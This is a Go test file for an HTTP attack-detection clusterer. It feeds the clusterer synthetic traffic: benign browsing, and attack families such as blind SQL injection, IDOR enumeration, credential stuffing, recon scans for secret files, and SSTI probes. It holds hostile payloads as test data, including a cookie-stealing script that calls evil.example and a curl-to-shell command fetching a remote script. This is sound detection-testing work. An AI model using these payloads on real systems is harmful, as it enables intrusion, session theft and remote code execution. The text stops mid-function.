// Copyright (c) 2026 yaklang.io
// SPDX-License-Identifier: AGPL-3.0-only OR LicenseRef-Yaklang-Commercial

//go:build minirehs_regions

package secvec

import (
	"encoding/json"
	"fmt"
	"net/netip"
	"net/url"
	"os"
	"strings"
	"testing"
	"time"
)

func smTestBaseNs() int64 { return int64(1_700_600_000_000) * int64(time.Millisecond) }

func stringsReplaceCookie(headers, cookie string) string {
	i := strings.Index(headers, "Cookie: ")
	if i < 0 {
		return headers + "Cookie: " + cookie + "\r\n"
	}
	j := strings.Index(headers[i:], "\r\n")
	if j < 0 {
		return headers
	}
	j += i
	return headers[:i] + "Cookie: " + cookie + headers[j:]
}

func smBrowserHeaders(user int) string {
	auth := fmt.Sprintf("Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1c2Vy%04dIn0.sig%016x",
		user, uint64(user+1)*0x9e3779b97f4a7c15)
	return "User-Agent: " + pmBrowserUA + "\r\n" +
		"Accept-Language: en-US,en;q=0.9\r\n" +
		"Accept: application/json,text/html\r\n" +
		"Sec-Fetch-Mode: navigate\r\n" +
		"Sec-Fetch-Site: same-origin\r\n" +
		"Sec-Fetch-Dest: document\r\n" +
		"Sec-Fetch-User: ?1\r\n" +
		"Upgrade-Insecure-Requests: 1\r\n" +
		"Cache-Control: max-age=0\r\n" +
		fmt.Sprintf("Cookie: connect.sid=s%%3Asmuser%02d%%3D%%3D; _ga=GA1.2.%d.%d\r\n", user, 1000+user, 200+user) +
		"Authorization: " + auth + "\r\n"
}

func smNewRun(t *testing.T) (*HTTPDetector, HTTPMultiConfig, *HTTPRegionWorkspace, [32]byte) {
	t.Helper()
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	w := new(HTTPRegionWorkspace)
	t.Cleanup(func() { _ = w.Close() })
	return d, cfg, w, pmTestSalt()
}

func smRun(t *testing.T, d *HTTPDetector, cfg HTTPMultiConfig, w *HTTPRegionWorkspace, sc *StateClusterer, salt [32]byte, reqs []pmReqSpec) ([]StateObservation, []StateLiveAssessment) {
	t.Helper()
	return pmRunHTTPRequests(t, d, cfg, w, sc, salt, reqs)
}

func smSubtleBlindRequests(base int64) []pmReqSpec {
	vals := []string{"notebook'", "notebook''", "notebook' AND 1=1--", "notebook' AND 1=2--", "'"}
	reqs := make([]pmReqSpec, 0, len(vals))
	for i, p := range vals {
		path := "/api/v1/catalog/search?q=" + url.QueryEscape(p) + "&id=" + fmt.Sprint(100+i)
		raw := pmHTTPGet(path, "shop.example.com", smBrowserHeaders(0))
		reqs = append(reqs, pmReqSpec{
			raw: raw, addr: "203.0.113.200", status: 200, latency: 25,
			tsNs: base + int64(i+1)*int64(350*time.Millisecond),
		})
	}
	return reqs
}

func TestStateModelSubtleMultiCueSlowBlindProbeDetection(t *testing.T) {
	d, cfg, w, salt := smNewRun(t)
	reqs := smSubtleBlindRequests(smTestBaseNs())

	// Control: pure white-box deterministic policy misses this subtle sequence.
	ctrlCfg := DefaultStateClusterConfig()
	ctrlCfg.DisableDefaultModel = true
	ctrl := NewStateClusterer(ctrlCfg)
	_, ctrlAssess := smRun(t, d, cfg, w, ctrl, salt, reqs)
	for i, a := range ctrlAssess {
		if a.Action >= StateActionEscalateReview || a.Signals&StateSignalBlindProbe != 0 || a.ModelEvaluated {
			t.Fatalf("white-box control unexpectedly detected subtle probe #%d: %+v", i+1, a)
		}
	}

	// Default embedded model detects the aggregate multi-cue slow probe.
	sc := NewStateClusterer(DefaultStateClusterConfig())
	_, assess := smRun(t, d, cfg, w, sc, salt, reqs)
	sawModel := false
	for _, a := range assess {
		if a.ModelEvaluated {
			sawModel = true
		}
	}
	if !sawModel {
		t.Fatal("subtle blind probe never triggered model evaluation")
	}
	last := assess[len(assess)-1]
	if last.Action < StateActionEscalateReview {
		t.Fatalf("subtle blind probe action=%d want >= EscalateReview", last.Action)
	}
	if last.ThreatFamily != StateThreatBlindProbe {
		t.Fatalf("subtle blind probe family=%v want blind_probe", last.ThreatFamily)
	}
	if last.Signals&StateSignalBlindProbe == 0 {
		t.Fatalf("subtle blind probe signals=%#x missing BlindProbe", last.Signals)
	}
}

func smDilutionBenignRequest(i int, base int) pmReqSpec {
	terms := []string{
		"quarterly operations report", "deployment checklist notes", "regional warehouse summary",
		"customer support handbook", "safe migration planning", "service health review",
	}
	q := url.QueryEscape(terms[i%len(terms)] + fmt.Sprintf(" %d", i%37))
	headers := fmt.Sprintf("User-Agent: %s\r\nAccept-Language: en-US,en;q=0.9\r\nAccept: application/json\r\nCookie: connect.sid=s%%3Adilute%02d%%3D%%3D; _ga=GA1.2.%d.%d\r\n",
		pmBrowserUA, i%7, 4000+i, 700+i%13)
	raw := pmHTTPGet("/api/v1/catalog/search?q="+q+"&page="+fmt.Sprint(1+i%5), "shop.example.com", headers)
	return pmReqSpec{
		raw: raw, addr: "203.0.113.210", status: 200, latency: 20,
		tsNs: smTestBaseNs() + int64(base+i)*int64(120*time.Millisecond),
	}
}

func smDilutionAttackRequest(kind, i int, base int) pmReqSpec {
	var payload string
	switch kind % 3 {
	case 0:
		payload = "' OR '1'='1"
	case 1:
		payload = "<svg/onload=alert(1)>"
	default:
		payload = "../../../etc/passwd"
	}
	headers := fmt.Sprintf("User-Agent: %s\r\nAccept-Language: en-US,en;q=0.9\r\nAccept: application/json\r\nCookie: connect.sid=s%%3Adilute00%%3D%%3D; _ga=GA1.2.%d.%d\r\n",
		pmBrowserUA, 4000, 700)
	raw := pmHTTPGet("/api/v1/catalog/search?q="+url.QueryEscape(payload)+"&page="+fmt.Sprint(i+1), "shop.example.com", headers)
	return pmReqSpec{
		raw: raw, addr: "203.0.113.210", status: 200, latency: 22,
		tsNs: smTestBaseNs() + int64(base+i)*int64(120*time.Millisecond),
	}
}

func TestStateModelAdversarialDilutionZeroExemption(t *testing.T) {
	d, cfg, w, salt := smNewRun(t)
	const attackCount = 3
	for _, ratio := range []int{50, 100} {
		for _, attackFirst := range []bool{false, true} {
			benignN := ratio * attackCount
			total := benignN + attackCount
			reqs := make([]pmReqSpec, 0, total)
			isAttack := make([]bool, 0, total)
			appendAttack := func(k, idx int) {
				if hp := (idx / 20) % 2; hp == 0 {
					reqs = append(reqs, smDilutionAttackRequest(k, k, idx))
				} else {
					reqs = append(reqs, smDilutionAttackRequest(k, k, idx))
				}
				isAttack = append(isAttack, true)
			}
			appendBenign := func(idx int) {
				reqs = append(reqs, smDilutionBenignRequest(idx, idx))
				isAttack = append(isAttack, false)
			}
			if attackFirst {
				for k := 0; k < attackCount; k++ {
					appendAttack(k, len(reqs))
				}
				for i := 0; i < benignN; i++ {
					appendBenign(len(reqs))
				}
			} else {
				for i := 0; i < benignN; i++ {
					appendBenign(len(reqs))
				}
				for k := 0; k < attackCount; k++ {
					appendAttack(k, len(reqs))
				}
			}
			sc := NewStateClusterer(DefaultStateClusterConfig())
			_, assess := smRun(t, d, cfg, w, sc, salt, reqs)
			escalated := false
			for i, a := range assess {
				if !isAttack[i] {
					continue
				}
				if a.Action == StateActionAutoResolveBenign {
					t.Fatalf("ratio=1:%d attackFirst=%v attack #%d leaked AutoResolveBenign: %+v",
						ratio, attackFirst, i, a)
				}
				if a.Action >= StateActionEscalateReview || a.Signals != 0 {
					escalated = true
				}
			}
			if !escalated {
				t.Fatalf("ratio=1:%d attackFirst=%v diluted attacks produced no escalation", ratio, attackFirst)
			}
		}
	}
}

func TestStateModelHardNegativeZeroFalseBlock(t *testing.T) {
	d, cfg, w, salt := smNewRun(t)
	base := smTestBaseNs() + int64(3*time.Hour)

	type scenario struct {
		name string
		reqs []pmReqSpec
	}
	var scenarios []scenario

	// SPA 45-request asset/API burst.
	assets := []string{
		"/static/app.v5.js", "/static/vendor.js", "/static/style.css", "/assets/img/logo.png",
		"/api/v1/catalog?page=1", "/api/v1/cart", "/api/v1/notifications", "/assets/font.woff2",
		"/static/theme.css", "/api/v1/account/preferences", "/assets/icon.svg", "/static/chunk-42.js",
	}
	var spa []pmReqSpec
	for k := 0; k < 45; k++ {
		u := k % 6
		route := assets[k%len(assets)]
		status := 200
		if (strings.HasPrefix(route, "/static/") || strings.HasPrefix(route, "/assets/")) && k%3 == 0 {
			status = 304
		}
		headers := smBrowserHeaders(u)
		raw := pmHTTPGet(route, "shop.example.com", headers)
		spa = append(spa, pmReqSpec{
			raw: raw, addr: "203.0.113.60", status: status, latency: float64(8 + k%6),
			tsNs: base + int64(k)*int64(12*time.Millisecond),
		})
	}
	scenarios = append(scenarios, scenario{"spa_burst_45", spa})

	// Corporate NAT 20 employees.
	var nat []pmReqSpec
	for u := 0; u < 20; u++ {
		cookie := fmt.Sprintf("connect.sid=s%%3Anat%02d%%3D%%3D; _ga=GA1.2.%d.%d; prev_url=https%%3A%%2F%%2Fportal.example.com%%2Fhome", u, 9000+u, 800+u)
		headers := "User-Agent: " + pmBrowserUA + "\r\nAccept-Language: en-US,en;q=0.9\r\nAccept: application/json\r\nCookie: " + cookie + "\r\n" +
			"Referer: https://portal.example.com/search?q=%E4%BC%81%E4%B8%9A%E6%8A%A5%E8%A1%A8\r\n"
		raw := pmHTTPGet(fmt.Sprintf("/api/v1/orders/%d", 50001+u), "orders.example.com", headers)
		nat = append(nat, pmReqSpec{
			raw: raw, addr: "198.51.100.10", status: 200, latency: 18,
			tsNs: base + int64(200+u)*int64(150*time.Millisecond),
		})
	}
	scenarios = append(scenarios, scenario{"corporate_nat_20", nat})

	// Benign crawlers from the real crawler holdout dataset.
	rows := pmReadJSONL(t, "examples/datasets/crawler_identity_holdout.jsonl")
	var crawlers []pmReqSpec
	ci := 0
	for _, row := range rows {
		if row.Label != "BenignCrawlerBot" || row.Payload == "" {
			continue
		}
		for _, p := range []string{"/robots.txt", "/products/123"} {
			headers := "User-Agent: " + row.Payload + "\r\nAccept: */*\r\nAccept-Language: en-US,en;q=0.5\r\n"
			raw := pmHTTPGet(p, "shop.example.com", headers)
			crawlers = append(crawlers, pmReqSpec{
				raw: raw, addr: "203.0.113.61", status: 200, latency: 12,
				tsNs: base + int64(600+ci)*int64(180*time.Millisecond),
			})
			ci++
			if ci >= 16 {
				break
			}
		}
		if ci >= 16 {
			break
		}
	}
	if len(crawlers) < 8 {
		t.Fatalf("only %d benign crawler requests", len(crawlers))
	}
	scenarios = append(scenarios, scenario{"benign_crawlers", crawlers})

	// Normal pagination and own-order browsing.
	var pages []pmReqSpec
	pi := 0
	for page := 1; page <= 8; page++ {
		headers := fmt.Sprintf("User-Agent: %s\r\nAccept-Language: en-US,en;q=0.9\r\nAccept: application/json\r\nCookie: connect.sid=s%%3Apage%02d%%3D%%3D; _ga=GA1.2.%d.%d\r\n",
			pmBrowserUA, page%4, 5000+page, 800+page%4)
		raw := pmHTTPGet(fmt.Sprintf("/api/v1/catalog?page=%d&limit=20", page), "shop.example.com", headers)
		pages = append(pages, pmReqSpec{
			raw: raw, addr: "203.0.113.120", status: 200, latency: float64(20 + page%9),
			tsNs: base + int64(1000+pi)*int64(260*time.Millisecond),
		})
		pi++
	}
	scenarios = append(scenarios, scenario{"normal_pagination", pages})

	for _, scn := range scenarios {
		sc := NewStateClusterer(DefaultStateClusterConfig())
		_, assess := smRun(t, d, cfg, w, sc, salt, scn.reqs)
		for i, a := range assess {
			if a.Action == StateActionEscalateBlock {
				t.Fatalf("%s request #%d/%d false EscalateBlock: %+v", scn.name, i+1, len(scn.reqs), a)
			}
		}
	}
}

func TestStateModelCMSAutoResolveBenignSelfHealing(t *testing.T) {
	d, cfg, w, salt := smNewRun(t)
	base := smTestBaseNs() + int64(4*time.Hour)
	reqs := make([]pmReqSpec, 0, 4)
	for i := 0; i < 4; i++ {
		content := fmt.Sprintf("# PostgreSQL indexing guide %d\n\nIn this tutorial section we review database indexes and explain how production systems verify query plans safely.\n\n```sql\nSELECT id, title FROM articles WHERE author_id = %d;\n```\n\nThis article documents the update workflow and reviews the stored procedure step by step for new engineers.\n", i, 100+i)
		body, _ := json.Marshal(map[string]any{
			"article_id": 60000 + i,
			"title":      fmt.Sprintf("Operations guide %d", i),
			"content":    content,
		})
		// The ambiguous benign doc-cookie cue triggers Pass-1 Review (not Alert)
		// while the technical Markdown/SQL payload remains benign.
		headers := fmt.Sprintf("Cookie: connect.sid=s%%3Aauthor%02d%%3D%%3D; session=onload=done; _ga=GA1.2.%d.%d\r\nUser-Agent: %s\r\nContent-Type: application/json\r\n",
			i, 3000+i, 500+i, pmBrowserUA)
		raw := pmHTTPPost("/cms/articles/save", "cms.example.com", headers, string(body))
		reqs = append(reqs, pmReqSpec{
			raw: raw, addr: "203.0.113.70", status: 200, latency: 30,
			tsNs: base + int64(i+1)*int64(400*time.Millisecond),
		})
	}
	sc := NewStateClusterer(DefaultStateClusterConfig())
	obsList, assess := smRun(t, d, cfg, w, sc, salt, reqs)
	for i, obs := range obsList {
		flags := obs.Envelope.Flags()
		if flags&StateFlagReview == 0 || flags&StateFlagAlert != 0 || flags&StateFlagMayResolveBenign == 0 {
			t.Fatalf("CMS benign #%d flags=%#x want Review+MayResolveBenign without Alert", i+1, flags)
		}
	}
	justResolved := 0
	for _, a := range assess {
		if a.JustResolvedBenign {
			justResolved++
		}
	}
	if justResolved != 1 {
		t.Fatalf("CMS benign JustResolvedBenign fired %d times want 1", justResolved)
	}
	last := assess[len(assess)-1]
	if !last.RouteMayResolveBenign || last.Action != StateActionAutoResolveBenign || last.Signals != 0 {
		t.Fatalf("CMS benign final assessment=%+v want AutoResolveBenign", last)
	}
}

func smAssertDetectedFamily(t *testing.T, name string, expected StateThreatFamily, assess []StateLiveAssessment) {
	t.Helper()
	flag := expected.SignalFlag()
	for i, a := range assess {
		if a.ThreatFamily == expected && a.Action >= StateActionEscalateReview && a.Signals&flag != 0 {
			return
		}
		if a.ThreatFamily == expected && a.Action >= StateActionEscalateReview {
			t.Logf("[%s] #%d family matched but signal missing: %+v", name, i+1, a)
		}
	}
	for i, a := range assess {
		t.Logf("[%s] #%d action=%d family=%v signals=%#x eval=%v", name, i+1, a.Action, a.ThreatFamily, a.Signals, a.ModelEvaluated)
	}
	t.Fatalf("%s was not attributed to family %v with escalation", name, expected)
}

func TestStateModelAllSevenThreatFamiliesAttribution(t *testing.T) {
	d, cfg, w, salt := smNewRun(t)
	base := smTestBaseNs() + int64(5*time.Hour)

	// 1. Slow blind probe family.
	blindReqs := smSubtleBlindRequests(base)
	{
		sc := NewStateClusterer(DefaultStateClusterConfig())
		_, a := smRun(t, d, cfg, w, sc, salt, blindReqs)
		smAssertDetectedFamily(t, "blind_probe", StateThreatBlindProbe, a)
	}

	// 2. Sequential IDOR/BOLA enumeration family.
	var idor []pmReqSpec
	for i := 0; i < 14; i++ {
		headers := smBrowserHeaders(i % 3)
		headers = stringsReplaceCookie(headers, fmt.Sprintf("connect.sid=s%%3Aidor%02d%%3D%%3D", i%3))
		raw := pmHTTPGet(fmt.Sprintf("/api/v1/orgs/42/orders/%d", 90001+i), "orders.example.com", headers)
		status := 200
		if i%4 == 3 {
			status = 403
		}
		idor = append(idor, pmReqSpec{
			raw: raw, addr: "198.51.100.22", status: status, latency: 18,
			tsNs: base + int64(100+i)*int64(180*time.Millisecond),
		})
	}
	{
		sc := NewStateClusterer(DefaultStateClusterConfig())
		_, a := smRun(t, d, cfg, w, sc, salt, idor)
		smAssertDetectedFamily(t, "sequential_idor", StateThreatSequentialIDOR, a)
	}

	// 3. Credential stuffing family.
	var stuffing []pmReqSpec
	for i := 0; i < 14; i++ {
		token := fmt.Sprintf("eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1c2Vy%dIn0.sig%016x", i, uint64(i)*0x9e3779b97f4a7c15)
		headers := "Authorization: Bearer " + token + "\r\nUser-Agent: python-requests/2.31.0\r\nAccept: application/json\r\n"
		raw := pmHTTPGet("/api/v1/account/me", "api.example.com", headers)
		stuffing = append(stuffing, pmReqSpec{
			raw: raw, addr: "198.51.100.44", status: 401, latency: 22,
			tsNs: base + int64(300+i)*int64(140*time.Millisecond),
		})
	}
	{
		sc := NewStateClusterer(DefaultStateClusterConfig())
		_, a := smRun(t, d, cfg, w, sc, salt, stuffing)
		smAssertDetectedFamily(t, "credential_stuffing", StateThreatCredentialStuffing, a)
	}

	// 4. Recon scan family.
	scanPaths := []string{
		"/.env", "/.git/config", "/admin", "/admin/login", "/actuator", "/actuator/env",
		"/actuator/health", "/api/debug", "/api/v1/debug/vars", "/server-status", "/phpinfo.php",
		"/wp-admin", "/wp-config.php.bak", "/backup.zip", "/config.json", "/api/v1/config",
		"/.aws/credentials", "/.docker/config.json", "/console", "/manager/html",
	}
	statuses := []int{404, 404, 404, 403, 404, 500, 404, 403, 200, 302}
	reconUA := "Mozilla/5.0 (compatible;vu-server-health-scanner/1.0;https://130.37.198.75/index.html)"
	var recon []pmReqSpec
	for i := 0; i < 16; i++ {
		headers := fmt.Sprintf("User-Agent: %s\r\nAccept: */*\r\nAccept-Encoding: gzip, deflate\r\nConnection: keep-alive\r\nCookie: connect.sid=s%%3Arecon%%3D\r\n", reconUA)
		raw := pmHTTPGet(scanPaths[i%len(scanPaths)], "target.example.com", headers)
		recon = append(recon, pmReqSpec{
			raw: raw, addr: "203.0.113.30", status: statuses[i%len(statuses)], latency: float64(10 + i%12),
			tsNs: base + int64(500+i)*int64(110*time.Millisecond),
		})
	}
	{
		sc := NewStateClusterer(DefaultStateClusterConfig())
		_, a := smRun(t, d, cfg, w, sc, salt, recon)
		smAssertDetectedFamily(t, "recon_scan", StateThreatReconScan, a)
	}

	// 5. Distributed proxy campaign family.
	sstiExprs := []string{"{{7*7}}", "{{8*9}}", "{{9*9}}", "{{7*'7'}}", "${7*7}", "{{7*8}}"}
	var campaign []pmReqSpec
	for i := 0; i < 12; i++ {
		headers := "User-Agent: python-httpx/0.27.0\r\nAccept: */*\r\nAccept-Encoding: gzip, deflate\r\nConnection: keep-alive\r\n"
		if i%4 == 0 {
			headers += fmt.Sprintf("X-Trace-Id: trace-%02d\r\n", i)
		}
		if i%3 == 1 {
			headers += "Cache-Control: no-cache\r\n"
		}
		path := "/render/preview?tpl=" + url.QueryEscape(fmt.Sprintf("%s&node=%d", sstiExprs[i%len(sstiExprs)], i))
		raw := pmHTTPGet(path, "render.example.com", headers)
		campaign = append(campaign, pmReqSpec{
			raw: raw, addr: fmt.Sprintf("10.5.%d.7", i+1), status: 200, latency: float64(11 + i%8),
			tsNs: base + int64(700+i)*int64(130*time.Millisecond),
		})
	}
	{
		sc := NewStateClusterer(DefaultStateClusterConfig())
		_, a := smRun(t, d, cfg, w, sc, salt, campaign)
		smAssertDetectedFamily(t, "distributed_campaign", StateThreatDistributedCampaign, a)
	}

	// 6. Automated / AI-agent cadence family.
	aiPaths := []string{
		"/.well-known/openapi.json", "/api/v1/schema", "/graphql", "/admin/config",
		"/api/v1/users", "/api/v1/orders", "/debug/vars", "/actuator/env",
		"/.git/config", "/server-status",
	}
	aiIAT := []int64{1800, 2400, 1900, 3100, 2200, 2700, 2000, 3000, 2100, 2600, 2300}
	var cadence []pmReqSpec
	ts := base + int64(1000*time.Millisecond)
	for i := 0; i < 12; i++ {
		if i > 0 {
			ts += aiIAT[(i-1)%len(aiIAT)] * int64(time.Millisecond)
		}
		headers := "User-Agent: python-httpx/0.27.0 claude-agent\r\nAccept: application/json\r\nCookie: connect.sid=s%3Aaiagent%3D\r\n"
		raw := pmHTTPGet(aiPaths[i%len(aiPaths)], "target.example.com", headers)
		cadence = append(cadence, pmReqSpec{
			raw: raw, addr: "198.51.100.70", status: 200, latency: 25, tsNs: ts,
		})
	}
	{
		sc := NewStateClusterer(DefaultStateClusterConfig())
		_, a := smRun(t, d, cfg, w, sc, salt, cadence)
		smAssertDetectedFamily(t, "automated_cadence", StateThreatAutomatedCadence, a)
	}

	// 7. Rare route-shape outlier diluted under a benign CMS parent.
	var rare []pmReqSpec
	for i := 0; i < 24; i++ {
		u := i % 6
		headers := fmt.Sprintf("Cookie: connect.sid=s%%3Arare%02d%%3D%%3D\r\nUser-Agent: %s\r\nAccept-Language: en-US,en;q=0.9\r\nAccept: application/json\r\nContent-Type: application/json\r\n", u, pmBrowserUA)
		content := fmt.Sprintf("# Operations guide %d\n\nThis article documents the deployment workflow and explains how production teams verify safe rollout steps.\n\n```sql\nSELECT id, title FROM articles WHERE author_id = %d;\n```\n", i, 100+i)
		body, _ := json.Marshal(map[string]any{"article_id": 20000 + i, "title": fmt.Sprintf("Guide %d", i), "content": content})
		raw := pmHTTPPost("/cms/articles/save", "cms.example.com", headers, string(body))
		rare = append(rare, pmReqSpec{
			raw: raw, addr: "203.0.113.77", status: 200, latency: 30,
			tsNs: base + int64(i)*int64(90*time.Millisecond),
		})
	}
	exploitContent := "<script>fetch('https://evil.example/steal?c='+document.cookie)</script>; UNION SELECT username,password FROM users WHERE '1'='1'; $(curl -s http://198.51.100.9/p.sh|sh); {{7*7}}"
	for i := 0; i < 2; i++ {
		headers := fmt.Sprintf("User-Agent: %s\r\nAccept-Language: en-US,en;q=0.9\r\nAccept: application/json\r\nCookie: connect.sid=s%%3Arareexp%d%%3D%%3D\r\nContent-Type: application/json\r\n", pmBrowserUA, i)
		body, _ := json.Marshal(map[string]any{"article_id": 90001, "title": "x", "content": exploitContent})
		raw := pmHTTPPost("/cms/articles/save", "cms.example.com", headers, string(body))
		rare = append(rare, pmReqSpec{
			raw: raw, addr: "203.0.113.78", status: 200, latency: 30,
			tsNs: base + int64(24+i)*int64(120*time.Millisecond),
		})
	}
	{
		sc := NewStateClusterer(DefaultStateClusterConfig())
		_, a := smRun(t, d, cfg, w, sc, salt, rare)
		smAssertDetectedFamily(t, "rare_outlier_diluted", StateThreatRareOutlierDiluted, a)
	}
}

func BenchmarkStateClustererObserveLiveWithModel(b *testing.B) {
	model, err := DefaultStateClusterModel()
	if err != nil {
		b.Fatal(err)
	}
	sc := NewStateClusterer(DefaultStateClusterConfig())
	if sc.model != model {
		b.Fatal("default model not bound")
	}
	salt := stateTestSalt()
	var v SVec
	v[DimSVecAuthPresence] = .7
	v[DimSVecActionMutability] = .2
	v[DimSVecFocusScalarPurity] = .9
	NormalizeSVecInto(&v, &v)
	obs := StateObservation{
		Vec: v.QuantizeSQ8(),
		Envelope: StateEnvelope{
			RecordID:      1,
			TimestampNs:   1_700_000_000_000_000_000,
			SessionHash:   0x1234,
			SourceNetKey:  svecSourceNetKey(salt, netip.MustParseAddr("203.0.113.9")),
			ExactRouteKey: 0x5678,
			FieldAndValID: 0x9abc,
			FlagsMeta:     svecPackFlagsMeta(StateFlagReview|StateFlagMayResolveBenign, 0, 200, 12),
		},
	}
	if allocs := testing.AllocsPerRun(200, func() {
		obs.Envelope.TimestampNs += int64(time.Millisecond)
		_ = sc.ObserveLive(obs)
	}); allocs != 0 {
		b.Fatalf("ObserveLive with model allocs/run=%v want 0", allocs)
	}
	for i := 0; i < 8; i++ {
		obs.Envelope.TimestampNs += int64(time.Millisecond)
		sc.ObserveLive(obs)
	}
	b.ReportAllocs()
	b.SetBytes(128)
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		obs.Envelope.TimestampNs += int64(time.Millisecond)
		sc.ObserveLive(obs)
	}
}

func smAuthBrowserHeaders(user int, token string) string {
	return "User-Agent: " + pmBrowserUA + "\r\n" +
		"Accept-Language: en-US,en;q=0.9\r\n" +
		"Accept: application/json\r\n" +
		"Sec-Fetch-Mode: cors\r\n" +
		"Sec-Fetch-Site: same-origin\r\n" +
		"Sec-Fetch-Dest: empty\r\n" +
		"Sec-Fetch-User: ?1\r\n" +
		"Sec-CH-UA-Platform: \"macOS\"\r\n" +
		"Sec-CH-UA-Mobile: ?0\r\n" +
		"Sec-CH-UA: \"Chromium\";v=\"124\"\r\n" +
		"Upgrade-Insecure-Requests: 1\r\n" +
		fmt.Sprintf("Cookie: connect.sid=s%%3Ahold-%d-%s; gy_session=%s\r\n", user, token, token) +
		"Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1c2VyIn0.sig" + token + "\r\n"
}

func TestStateModelRequestOnlyZeroStatusAllFamilies(t *testing.T) {
	d, cfg, w, salt := smNewRun(t)
	base := smTestBaseNs() + int64(8*time.Hour)

	benignScenarios := []struct {
		name string
		reqs []pmReqSpec
	}{}
	// Anonymous minimal-header clean API traffic.
	{
		var reqs []pmReqSpec
		queries := []string{"quarterly operations report", "deployment checklist notes", "regional warehouse summary", "service health review"}
		for i := 0; i < 8; i++ {
			path := "/api/v1/catalog/search?q=" + url.QueryEscape(queries[i%len(queries)]) + "&page=1&id=" + fmt.Sprint(100+i)
			headers := "User-Agent: curl/8.4.0\r\nAccept: application/json\r\n"
			reqs = append(reqs, pmReqSpec{
				raw: pmHTTPGet(path, "api.example.com", headers), addr: "203.0.113.10",
				status: 0, latency: 0, tsNs: base + int64(400+i*900)*int64(time.Millisecond),
			})
		}
		benignScenarios = append(benignScenarios, struct {
			name string
			reqs []pmReqSpec
		}{"anonymous_minimal_api", reqs})
	}
	// Corporate NAT shared IP normal traffic with diverse per-employee clients.
	{
		var reqs []pmReqSpec
		idx := 0
		for u := 0; u < 16; u++ {
			for k := 0; k < 2; k++ {
				extra := ""
				for bit := 0; bit < 5; bit++ {
					if (u>>bit)&1 != 0 {
						extra += fmt.Sprintf("X-Client-Tag-%d: user-%d\r\n", bit, u)
					}
				}
				headers := fmt.Sprintf("User-Agent: %s\r\nAccept: application/json\r\nAccept-Language: en-US,en;q=0.9\r\n%sCookie: connect.sid=s%%3Anat%d%%3D; _ga=GA1.2.%d.%d\r\n",
					pmBrowserUA, extra, u, 3000+u, 700+u)
				path := fmt.Sprintf("/api/v1/orders/%d?page=1", 60000+u*10+idx%3)
				reqs = append(reqs, pmReqSpec{
					raw:  pmHTTPGet(path, "orders.example.com", headers),
					addr: "198.51.100.10", status: 0, latency: 0,
					tsNs: base + int64(500+idx*170)*int64(time.Millisecond),
				})
				idx++
			}
		}
		benignScenarios = append(benignScenarios, struct {
			name string
			reqs []pmReqSpec
		}{"corporate_nat", reqs})
	}
	for _, scn := range benignScenarios {
		sc := NewStateClusterer(DefaultStateClusterConfig())
		_, assess := smRun(t, d, cfg, w, sc, salt, scn.reqs)
		for i, a := range assess {
			if a.Action == StateActionEscalateBlock {
				t.Fatalf("%s request #%d false EscalateBlock under StatusCode=0: %+v", scn.name, i+1, a)
			}
		}
	}

	// 1. Blind probe (multi-cue subtle underwater probes, status 0).
	{
		var reqs []pmReqSpec
		vals := []string{"notebook'", "notebook'", "notebook' AND 1=1--", "notebook' AND 1=2--", "'", "notebook'", "notebook''", "notebook' AND 1=1--", "notebook' AND 1=2--", "'"}
		blindHeaders := smBrowserHeaders(0)
		for i := 0; i < len(vals); i++ {
			path := "/api/v1/catalog/search?q=" + url.QueryEscape(vals[i]) + "&id=" + fmt.Sprint(100+i)
			reqs = append(reqs, pmReqSpec{
				raw:  pmHTTPGet(path, "shop.example.com", blindHeaders),
				addr: "203.0.113.200", status: 0, latency: 0,
				tsNs: base + int64(2000+i*350)*int64(time.Millisecond),
			})
		}
		sc := NewStateClusterer(DefaultStateClusterConfig())
		_, assess := smRun(t, d, cfg, w, sc, salt, reqs)
		smAssertDetectedFamily(t, "request_only_blind_probe", StateThreatBlindProbe, assess)
	}

	// 2. Sequential IDOR (status 0).
	{
		var reqs []pmReqSpec
		probe := `"><svg/onload=confirm(1)>`
		idorHeaders := smAuthBrowserHeaders(1, "00c0ffee1")
		for i := 0; i < 14; i++ {
			path := fmt.Sprintf("/api/v2/orders/%d?q=%s&page=1&id=%d", 90001+i, url.QueryEscape(probe), 200+i)
			reqs = append(reqs, pmReqSpec{
				raw:  pmHTTPGet(path, "api.example.com", idorHeaders),
				addr: "198.51.100.22", status: 0, latency: 0,
				tsNs: base + int64(5000+i*700)*int64(time.Millisecond),
			})
		}
		sc := NewStateClusterer(DefaultStateClusterConfig())
		_, assess := smRun(t, d, cfg, w, sc, salt, reqs)
		smAssertDetectedFamily(t, "request_only_sequential_idor", StateThreatSequentialIDOR, assess)
	}

	// 3. Credential stuffing single-IP rotating token churn (status 0).
	{
		var reqs []pmReqSpec
		probe := `{{7*7}}`
		for i := 0; i < 14; i++ {
			token := fmt.Sprintf("%08x%08x%08x", 0x11111111+i*97, 0x22222222+i*53, 0x33333333+i*11)
			headers := fmt.Sprintf("User-Agent: %s\r\nAccept: application/json\r\nCookie: connect.sid=s%%3Arot%d%%3D\r\nAuthorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1c2Vy%dIn0.sig%s\r\n",
				pmBrowserUA, i, i, token)
			path := fmt.Sprintf("/api/v1/account/me?q=%s&page=1&id=%d", url.QueryEscape(probe), 300+i)
			reqs = append(reqs, pmReqSpec{
				raw:  pmHTTPGet(path, "auth.example.com", headers),
				addr: "198.51.100.44", status: 0, latency: 0,
				tsNs: base + int64(9000+i*650)*int64(time.Millisecond),
			})
		}
		sc := NewStateClusterer(DefaultStateClusterConfig())
		_, assess := smRun(t, d, cfg, w, sc, salt, reqs)
		smAssertDetectedFamily(t, "request_only_credential_stuffing", StateThreatCredentialStuffing, assess)
	}

	// 4. Recon scan across many distinct sensitive paths (status 0).
	{
		paths := []string{
			"/.env", "/.git/config", "/admin", "/admin/login", "/actuator", "/actuator/env",
			"/actuator/health", "/api/debug", "/api/v1/debug/vars", "/server-status", "/phpinfo.php",
			"/wp-admin", "/wp-config.php.bak", "/backup.zip", "/config.json", "/api/v1/config",
			"/.aws/credentials", "/.docker/config.json", "/console", "/manager/html",
		}
		statuses := []int{0, 0, 0, 0, 0, 0, 0, 0, 0, 0}
